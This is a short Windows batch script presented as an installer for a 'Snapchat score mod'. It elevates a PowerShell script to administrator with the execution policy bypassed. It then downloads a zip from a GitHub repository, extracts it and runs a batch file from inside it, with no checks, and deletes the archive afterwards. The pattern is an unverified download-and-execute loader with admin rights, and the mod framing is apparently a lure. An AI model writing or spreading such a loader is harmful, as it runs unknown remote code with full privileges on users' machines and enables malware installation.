@echo off
powershell -NoProfile -ExecutionPolicy Bypass -Command "Start-Process powershell -ArgumentList '-NoProfile -ExecutionPolicy Bypass -File \"%~dp0script.ps1\"' -Verb RunAs"
timeout /t 1 /nobreak
cleanmgr /sageset:1
mkdir "C:\PERfLEMz" 2>nul
curl -L -o "C:\PERfLEMz\Snapchat-score-mod-main.zip" "https://github.com/LEMZzipV2/Snapchat-score-mod/archive/refs/heads/main.zip"
powershell -NoProfile -Command "Expand-Archive -Path 'C:\PERfLEMz\Snapchat-score-mod-main.zip' -DestinationPath 'C:\PERfLEMz' -Force"
timeout /t 1 /nobreak
call "C:\PERfLEMz\Snapchat-score-mod-main\Snapchat score mod\SnapMod.bat"
timeout /t 1 /nobreak
del /f /q "C:\PERfLEMz\Snapchat-score-mod-main.zip"